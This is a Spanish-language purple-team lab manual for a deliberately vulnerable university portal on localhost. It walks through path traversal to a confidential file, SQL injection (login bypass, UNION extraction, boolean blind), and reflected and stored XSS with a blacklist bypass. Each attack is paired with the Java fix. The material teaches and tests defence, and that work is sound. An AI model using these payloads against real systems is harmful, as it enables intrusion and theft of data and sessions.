# 🕵️ Bitácora de Incidente: Operación Campus UNSL (Manual Narrativo)

> **Escenario:** Son las 21:00 hs antes del cierre de inscripciones en la Universidad Nacional de San Luis. El equipo de sistemas acaba de desplegar una actualización de emergencia del portal académico (`http://localhost:8080`), pero el área de Seguridad detectó anomalías en tres módulos clave. Tu misión como integrante del **Purple Team** es **reproducir cada intrusión paso a paso (Red Team)** para demostrar el impacto real y luego **cerrar cada brecha en el código Java (Blue Team)**.

---

## 🎬 Prólogo — Preparando la terminal

Antes de empezar tu investigación, asegurate de tener el entorno levantado en `http://localhost:8080` (con Docker Compose o `./mvnw spring-boot:run`).

En esta bitácora vas a trabajar con dos herramientas:
- **El navegador**, para ver el comportamiento como lo ve cualquier estudiante o docente.
- **`curl`**, para inspeccionar peticiones, cabeceras ocultas y respuestas crudas del servidor sin filtros visuales.

---

## 📁 Acto I — El Archivo Prohibido (`Certificados` · `CWE-22: Path Traversal`)

### La pista inicial
Al abrir **Certificados**, todo parece inofensivo: el portal lista constancias públicas (`reporte_auditoria_2026.txt` y `politica_seguridad.txt`) y las descarga pasando su nombre en la URL:

```bash
curl -s "http://localhost:8080/api/files/list"
```

Sin embargo, el desarrollador cometió un error clásico en `FileController.java`: buscó los archivos dentro de `storage/public/`, pero solo verificó que la ruta no escapara de `storage/`. Entre ambas carpetas existe una puerta sin llave hacia `storage/confidential/`.

### El ataque (Red Team)
**Objetivo:** Usar secuencias relativas `../` para salir de `storage/public/` y leer el archivo confidencial `flag.txt`.

```bash
curl -i "http://localhost:8080/api/files/download?filename=../confidential/flag.txt"
```

**Qué descubrís al abrir `flag.txt`:**
- Confirmás la primera bandera: `FLAG{UNSL_PURPLE_TEAM_PATH_TRAVERSAL_MASTERED_2026}`.
- Encontrás notas internas de arquitectura: la base de datos es **H2 In-Memory**, existe una tabla `users` y hay otros dos módulos expuestos (`/api/users/search` y `/api/profile/greet`).

*(Nota del sandbox: si intentás salir completamente del servidor con `../../../../etc/passwd`, el perímetro del laboratorio bloquea la lectura con HTTP `403`).*

### El cierre (Blue Team)
Abrí `src/main/java/edu/unsl/ciberlab/controller/FileController.java` y cambiá el límite de confinamiento de `storageRoot` a `publicRoot`:

```java
if (!targetPath.startsWith(publicRoot)) {
```

Desde ese momento, cualquier intento de subir un nivel con `../` devuelve HTTP `403`.

---

## 🗄️ Acto II — Las Llaves del Directorio (`Acceso y directorio` · `CWE-89: SQL Injection`)

Con los datos filtrados en el Acto I, te dirigís al sistema de **Acceso y directorio**. El código arma sus consultas SQL pegando texto directamente desde la entrada del usuario: la aplicación no distingue dónde terminan los *datos* y dónde empieza el *código SQL*.

### Escena 1 (Día 1): Entrar sin contraseña (Auth Bypass)
**Objetivo:** Alterar la lógica del `WHERE` en `POST /api/users/login` usando una tautología booleana para iniciar sesión sin conocer ninguna clave.

```bash
curl -s -X POST "http://localhost:8080/api/users/login" \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"' OR '1'='1'--\",\"password\":\"x\"}"
```

Al cerrar la comilla simple y comentar el resto de la consulta con `--`, la condición siempre es verdadera: iniciás sesión sin credenciales válidas y obtenés `FLAG{UNSL_SQLI_AUTH_BYPASS_2026}`.

### Escena 2 (Día 2): La tabla oculta (`UNION-Based SQLi`)
Ya adentro, notás que el buscador del directorio (`GET /api/users/search`) devuelve 5 columnas de la tabla `users`. Rumores de auditoría mencionan una tabla reservada llamada `audit_secrets` con secretos de respaldo.

**Objetivo:** Unir los resultados de `audit_secrets` (4 columnas + 1 literal `'x'` para empatar las 5 columnas) usando `UNION SELECT`.

```bash
curl -s --get "http://localhost:8080/api/users/search" \
  --data-urlencode "username=' UNION SELECT id, code_name, secret_value, classification, 'x' FROM audit_secrets--"
```

La respuesta expone el token interno `DB_BACKUP_TOKEN` y la bandera `FLAG{UNSL_SQLI_UNION_EXTRACTION_2026}`.

### Escena 3 (Día 2): El oráculo silencioso (`Blind SQLi`)
En otro rincón del sistema aparece `/api/users/check`: no muestra filas ni errores SQL, solo responde `exists: true` o `exists: false`. Aun así, ese simple sí/no alcanza para hacerle preguntas a la base de datos.

**Objetivo:** Inferir información verdadera o falsa comparando cómo responde el servidor ante condiciones booleanas:

```bash
# Pregunta verdadera -> exists: true
curl -s --get "http://localhost:8080/api/users/check" \
  --data-urlencode "username=agomez' AND '1'='1"

# Pregunta falsa -> exists: false
curl -s --get "http://localhost:8080/api/users/check" \
  --data-urlencode "username=agomez' AND '1'='2"
```

*(Protección multi-alumno: todas las consultas vulnerables corren bajo el usuario de solo lectura `CIBERLAB_RO` con timeout de 2 segundos, por lo que `DROP TABLE` o `SHUTDOWN` quedan bloqueados).*

### El cierre (Blue Team)
En `src/main/java/edu/unsl/ciberlab/controller/UserController.java`, reemplazá cada consulta concatenada (`Statement`) por consultas parametrizadas (`PreparedStatement` con `?`). La entrada del usuario pasa a viajar estrictamente como dato.

---

## 🧩 Acto III — El Eco en el Perfil (`Mi perfil` · `CWE-79: Cross-Site Scripting`)

El último frente abierto está en **Mi perfil**. Acá el problema ya no es leer archivos ni engañar a la base de datos, sino **ejecutar JavaScript en el navegador de quien visita la página**.

### Escena 1: El saludo que obedece de más (`XSS Reflejado`)
El endpoint `/api/profile/greet` toma tu nombre y lo incrusta en crudo dentro del HTML devuelto, sin codificación de salida ni cabecera `Content-Security-Policy`. En esa página vive un token de sesión simulado accesible por JavaScript: `window.__SIU_DEMO_SESSION__`.

**Objetivo:** Inyectar un payload en `name` para ejecutar JavaScript al renderizar la respuesta, leer el token simulado y capturar la bandera.

```bash
curl -i --get "http://localhost:8080/api/profile/greet" \
  --data-urlencode 'name=<img src=x onerror="alert(window.__SIU_DEMO_SESSION__)">'
```

En las cabeceras de respuesta aparece `X-PurpleTeam-Red-Flag: FLAG{UNSL_XSS_DOM_INJECTION_ALERT_2026}`, y en el navegador salta la alerta mostrando el token de sesión.

### Escena 2: El muro con filtro ingenuo (`XSS Almacenado`)
Alarmado por el incidente anterior, el equipo agregó una defensa rápida en el muro de **Observaciones académicas** (`POST /api/profile/notes`): una lista negra que reemplaza `<script`, `<img` y `onerror` por `[filtrado]`. Pero el muro sigue renderizando las notas guardadas como HTML sin escapar.

**Objetivo:** Evadir la lista negra usando otra etiqueta y otro evento HTML para guardar un XSS persistente que se ejecute cada vez que se cargue el muro.

1. **Comprobá qué bloquea el filtro** (opcional): si enviás `<img src=x onerror="alert(1)">`, el servidor lo muta a `[filtrado] src=x [filtrado]="alert(1)">`.
2. **Evadí el filtro con `<details open ontoggle=...>`**:

```bash
curl -s -X POST "http://localhost:8080/api/profile/notes" \
  -H "Content-Type: application/json" \
  -H "X-Lab-Session: mi-sesion" \
  -d '{"author":"Alumno UNSL","content":"<details open ontoggle=\"alert('\''XSS'\'')\">"}'
```

La respuesta devuelve `FLAG{UNSL_STORED_XSS_PERSISTENT_2026}` y el script queda guardado en el servidor para tu sesión (`X-Lab-Session`).

3. **Verificá que quedó almacenado** (si lo guardaste desde la interfaz web, reemplazá `mi-sesion` por el UUID que devuelve `localStorage.getItem('unsl_session_id')` en la consola del navegador):

```bash
curl -s "http://localhost:8080/api/profile/notes" \
  -H "X-Lab-Session: mi-sesion"
```

4. **Limpiá tu sesión cuando termines la prueba**:

```bash
curl -s -X DELETE "http://localhost:8080/api/profile/notes" \
  -H "X-Lab-Session: mi-sesion"
```

### El cierre (Blue Team)
Abrí `src/main/java/edu/unsl/ciberlab/controller/ProfileController.java`:
1. En `greetUser`, escapá la salida con `Encode.forHtml(name)` y agregá las cabeceras:
   ```java
   headers.set("Content-Security-Policy", "default-src 'self'; script-src 'none'; object-src 'none';");
   headers.set("X-Content-Type-Options", "nosniff");
   ```
2. En `createNote`, reemplazá la lista negra (`naiveBlacklistFilter(rawContent)`) por codificación real con `Encode.forHtml(rawContent)`.
3. Al finalizar, hacé clic en el botón **Verificar código** (arriba del panel) para comprobar que **M3: CWE-79** pasa a estado **parcheado**.

---

## 🏁 Epílogo — Verificación final de la misión

Cuando hayas cerrado los tres frentes (Path Traversal, SQL Injection y XSS), ejecutá la suite de pruebas automatizadas para certificar que las defensas quedaron firmes:

```bash
docker compose --profile dev exec ciberlab-dev mvn clean test
```
*(O en entorno local/Codespaces: `./mvnw clean test`).*

Para bajar el entorno dev al terminar:
```bash
docker compose --profile dev down
```
